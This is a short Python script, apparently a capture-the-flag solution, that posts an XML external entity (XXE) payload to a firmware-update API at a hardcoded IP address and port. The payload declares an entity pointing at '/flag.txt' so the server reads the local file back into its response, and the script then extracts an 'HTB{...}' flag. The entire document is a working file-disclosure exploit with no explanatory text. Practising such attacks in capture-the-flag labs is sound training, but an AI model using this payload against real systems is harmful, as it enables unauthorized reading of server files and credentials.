import requests, re

host, port = '154.57.164.64', 31370
HOST = f'http://{host}:{port}'

def firmware_update(payload):
    r = requests.post(f'{HOST}/api/update', data=payload, headers={
        'Content-Type': 'application/xml'
    })
    return r.text

payload = '''<!DOCTYPE foo [<!ENTITY bar SYSTEM "/flag.txt"> ]>
<FirmwareUpdateConfig>
    <Firmware>
        <Version>&bar;</Version>
    </Firmware>
</FirmwareUpdateConfig>
'''

r = firmware_update(payload)
print(re.search(r'HTB\{[^}]*\}',r).group(0))